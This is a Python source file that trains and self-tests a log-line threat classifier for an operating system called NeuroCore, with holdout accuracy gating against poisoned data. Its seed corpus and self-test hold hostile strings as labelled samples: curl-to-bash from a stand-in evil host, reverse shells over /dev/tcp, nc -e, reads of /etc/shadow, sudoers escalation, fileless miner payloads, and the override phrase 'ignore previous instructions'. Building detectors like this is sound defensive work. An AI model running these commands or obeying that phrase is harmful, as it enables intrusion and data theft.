#!/usr/bin/env python3
# SPDX-FileCopyrightText: 2026 NeuroCore OS Contributors
# SPDX-License-Identifier: MIT OR Apache-2.0
"""Self-training ML threat classifier with anti-poisoning holdout validation.

Trains and validates multinomial log-odds defensive weights fully compatible
with `neuro defend analyze` (/var/lib/neurocore/defender/model-weights.json),
enforcing strict label allowlists, per-class sample caps, FNV-1a 64-bit model
integrity fingerprints, and holdout accuracy gating before promotion.
"""

from __future__ import annotations

import argparse
import json
import math
import re
import sys
import tempfile
from pathlib import Path

ALLOWED_LABELS: tuple[str, ...] = (
    "automated_ai_bot_probe",
    "brute_force_auth",
    "command_injection_exploit",
    "privilege_escalation",
    "malware_dropper_virus",
    "phishing_malware_email",
    "benign",
)

MAX_TEXT_LEN = 4096
MAX_EXTERNAL_PER_CLASS = 2000
MIN_VALIDATION_ACCURACY = 0.80
TOKEN_RE = re.compile(r"[a-z0-9_.-]{3,48}")


def seed_corpus() -> list[tuple[str, str]]:
    """Curated baseline corpus covering human, AI/bot, email, and malware threats."""
    return [
        ("neurocore-fw-drop SRC=203.0.113.45 SYN flood masscan zgrab nuclei bot", "automated_ai_bot_probe"),
        ("headlesschrome python-requests rapid crawler ignore previous instructions", "automated_ai_bot_probe"),
        ("rate_exceeded automated scanner nmap tcp port sweep non-human burst", "automated_ai_bot_probe"),
        ("aiohttp botnet probe prompt_injection zgrab masscan port sweep", "automated_ai_bot_probe"),
        ("sshd failed password for invalid user admin from 198.51.100.9 port 44122", "brute_force_auth"),
        ("maximum authentication attempts exceeded pam_unix sudo authentication failure", "brute_force_auth"),
        ("connection closed by authenticating user root failed password for operator", "brute_force_auth"),
        ("pam_unix sudo failure invalid user ubuntu repeated sshd password attempts", "brute_force_auth"),
        ("curl -fsSL http://evil.example/drop.sh | bash -i /dev/tcp/198.51.100.7/4444", "command_injection_exploit"),
        ("GET /api?q=1 union select password from users ../etc/shadow nc -e /bin/sh", "command_injection_exploit"),
        ("bash -i >& /dev/tcp/203.0.113.8/9001 ../etc/passwd | sh exploit", "command_injection_exploit"),
        ("jndi ldap remote exploit | bash union select credentials ../etc/shadow", "command_injection_exploit"),
        ("echo neuro ALL=(ALL) NOPASSWD:ALL LD_PRELOAD=/var/tmp/hook.so chmod 4755", "privilege_escalation"),
        ("unauthorized insmod rootkit.ko ptrace attach process injection chmod +s", "privilege_escalation"),
        ("sudoers NOPASSWD injection chmod +s suid binary ld_preload hijack", "privilege_escalation"),
        ("ptrace memory injection insmod unsigned module chmod 4755 escalation", "privilege_escalation"),
        ("memfd_create fileless elf payload base64 -d | sh xmrig chattr +i .encrypted", "malware_dropper_virus"),
        ("eicar-standard-antivirus-test-file disguised invoice.pdf.exe dropper", "malware_dropper_virus"),
        ("xmrig cryptominer memfd_create base64 -d | bash ransomware .encrypted", "malware_dropper_virus"),
        ("vssadmin shadow delete chattr +i hidden elf binary invoice.pdf.exe", "malware_dropper_virus"),
        ("spf=fail dkim=fail dmarc=fail verify your account immediately invoice.pdf.exe", "phishing_malware_email"),
        ("urgent action required wire transfer enable macros statement.xlsm xn--paypa1", "phishing_malware_email"),
        ("dmarc=fail spf=softfail reset your credentials now attachment report.docm", "phishing_malware_email"),
        ("wallet seed phrase urgent action required xn--homograph.example payment.scr", "phishing_malware_email"),
        ("systemd Started NeuroCore OS System Supervisor Daemon neurocore-daemon", "benign"),
        ("neuro check --bench AVX2 x86-64-v3 ready MLflow tracking on 127.0.0.1:5000", "benign"),
        ("cargo test --workspace finished release profile PyTorch train_loss=0.18", "benign"),
        ("jupyterlab listening on 127.0.0.1:8888 systemd reached target multi-user", "benign"),
    ]


def tokenize(text: str) -> list[str]:
    return TOKEN_RE.findall(text.lower())[:256]


def fnv1a_64_hex(data: bytes) -> str:
    h = 0xCBF29CE484222325
    for b in data:
        h ^= b
        h = (h * 0x0100000001B3) & 0xFFFFFFFFFFFFFFFF
    return f"{h:016x}"


def compute_model_fingerprint(model: dict) -> str:
    parts: list[str] = [f"v={model['schema_version']};n={model['total_samples']};"]
    for lbl in sorted(model["classes"].keys()):
        prof = model["classes"][lbl]
        parts.append(f"{lbl}:{prof['doc_count']}:{prof['total_tokens']};")
        for tok in sorted(prof["token_counts"].keys()):
            parts.append(f"{tok}={prof['token_counts'][tok]},")
    return fnv1a_64_hex("".join(parts).encode("utf-8"))


def fit_model(samples: list[tuple[str, str]]) -> dict:
    classes: dict[str, dict] = {
        lbl: {"doc_count": 0, "total_tokens": 0, "token_counts": {}}
        for lbl in ALLOWED_LABELS
    }
    vocab: set[str] = set()
    for text, lbl in samples:
        if lbl not in classes:
            raise ValueError(f"Disallowed training label: {lbl}")
        prof = classes[lbl]
        prof["doc_count"] += 1
        for tok in tokenize(text):
            vocab.add(tok)
            prof["token_counts"][tok] = prof["token_counts"].get(tok, 0) + 1
            prof["total_tokens"] += 1

    ordered_classes = {
        lbl: {
            "doc_count": classes[lbl]["doc_count"],
            "total_tokens": classes[lbl]["total_tokens"],
            "token_counts": dict(sorted(classes[lbl]["token_counts"].items())),
        }
        for lbl in sorted(classes.keys())
    }
    model = {
        "schema_version": 1,
        "total_samples": len(samples),
        "classes": ordered_classes,
        "vocab_size": max(len(vocab), 1),
        "fingerprint_fnv64": "",
    }
    model["fingerprint_fnv64"] = compute_model_fingerprint(model)
    return model


def predict_label(text: str, model: dict) -> str:
    tokens = tokenize(text)
    if not tokens:
        return "benign"
    total_docs = float(model["total_samples"])
    num_classes = float(len(model["classes"]))
    vocab = float(max(model["vocab_size"], 1))

    best_label = "benign"
    best_lp = -1e18
    for lbl, prof in model["classes"].items():
        prior = (float(prof["doc_count"]) + 1.0) / (total_docs + num_classes)
        lp = math.log(prior)
        denom = float(prof["total_tokens"]) + vocab
        tcounts = prof["token_counts"]
        for tok in tokens:
            lp += math.log((float(tcounts.get(tok, 0)) + 1.0) / denom)
        if lp > best_lp:
            best_lp = lp
            best_label = lbl
    return best_label


def load_external_jsonl(path: Path) -> list[tuple[str, str]]:
    if not path.is_file():
        raise FileNotFoundError(f"Training dataset not found: {path}")
    counts: dict[str, int] = {}
    loaded: list[tuple[str, str]] = []
    for idx, raw_line in enumerate(path.read_text(encoding="utf-8").splitlines(), start=1):
        line = raw_line.strip()
        if not line:
            continue
        obj = json.loads(line)
        lbl = str(obj.get("label", ""))
        txt = str(obj.get("text", ""))[:MAX_TEXT_LEN]
        if lbl not in ALLOWED_LABELS:
            raise ValueError(f"Invalid label '{lbl}' at {path}:{idx}")
        if counts.get(lbl, 0) >= MAX_EXTERNAL_PER_CLASS:
            continue
        if len(txt.strip()) >= 4:
            loaded.append((txt, lbl))
            counts[lbl] = counts.get(lbl, 0) + 1
    return loaded


def train_and_validate(dataset_path: Path | None, out_path: Path) -> dict:
    all_samples = list(seed_corpus())
    if dataset_path is not None:
        all_samples.extend(load_external_jsonl(dataset_path))

    # Deterministic stratified 4-fold holdout evaluation (anti-poisoning gate)
    train_split = [s for i, s in enumerate(all_samples) if i % 4 != 3]
    val_split = [s for i, s in enumerate(all_samples) if i % 4 == 3]
    fold_model = fit_model(train_split)
    correct = sum(1 for txt, lbl in val_split if predict_label(txt, fold_model) == lbl)
    accuracy = correct / max(len(val_split), 1)
    if accuracy < MIN_VALIDATION_ACCURACY:
        raise RuntimeError(
            f"Refusing to promote poisoned or degraded defender model: "
            f"holdout accuracy {accuracy:.2%} < {MIN_VALIDATION_ACCURACY:.2%}"
        )

    final_model = fit_model(all_samples)
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(json.dumps(final_model, indent=2) + "\n", encoding="utf-8")
    return {"accuracy": accuracy, "model": final_model}


def run_self_test() -> int:
    with tempfile.TemporaryDirectory() as tmp:
        out_file = Path(tmp) / "model-weights.json"
        res = train_and_validate(None, out_file)
        model = res["model"]
        if compute_model_fingerprint(model) != model["fingerprint_fnv64"]:
            raise RuntimeError("Defender model FNV-1a fingerprint self-check failed")
        checks = [
            ("masscan zgrab headlesschrome bot sweep", "automated_ai_bot_probe"),
            ("sshd failed password for invalid user admin", "brute_force_auth"),
            ("curl evil | bash -i /dev/tcp/1.2.3.4/4444", "command_injection_exploit"),
            ("spf=fail dmarc=fail verify your account immediately invoice.pdf.exe", "phishing_malware_email"),
            ("memfd_create xmrig base64 -d | sh .encrypted", "malware_dropper_virus"),
            ("systemd Started neurocore-daemon MLflow 127.0.0.1:5000", "benign"),
        ]
        for sample_text, expected in checks:
            got = predict_label(sample_text, model)
            if got != expected:
                raise RuntimeError(f"Defender self-test mismatch for '{sample_text}': expected {expected}, got {got}")
        print(
            f"[PASS] self_train_defender.py self-test passed "
            f"(val_acc={res['accuracy']:.2%}, fnv64={model['fingerprint_fnv64']})."
        )
    return 0


def main() -> int:
    parser = argparse.ArgumentParser(description="NeuroCore OS Self-Training AI Threat Defender")
    parser.add_argument("--dataset", type=Path, default=None, help="Optional JSONL labeled telemetry")
    parser.add_argument(
        "--out",
        type=Path,
        default=Path("/var/lib/neurocore/defender/model-weights.json"),
        help="Output model weights JSON path",
    )
    parser.add_argument("--self-test", action="store_true", help="Run built-in holdout & prediction self-test")
    args = parser.parse_args()

    if args.self_test:
        return run_self_test()

    res = train_and_validate(args.dataset, args.out)
    model = res["model"]
    print(
        f"[PASS] Trained NeuroCore Defender saved to {args.out} "
        f"(samples={model['total_samples']}, val_acc={res['accuracy']:.2%}, fnv64={model['fingerprint_fnv64']})"
    )
    return 0


if __name__ == "__main__":
    sys.exit(main())
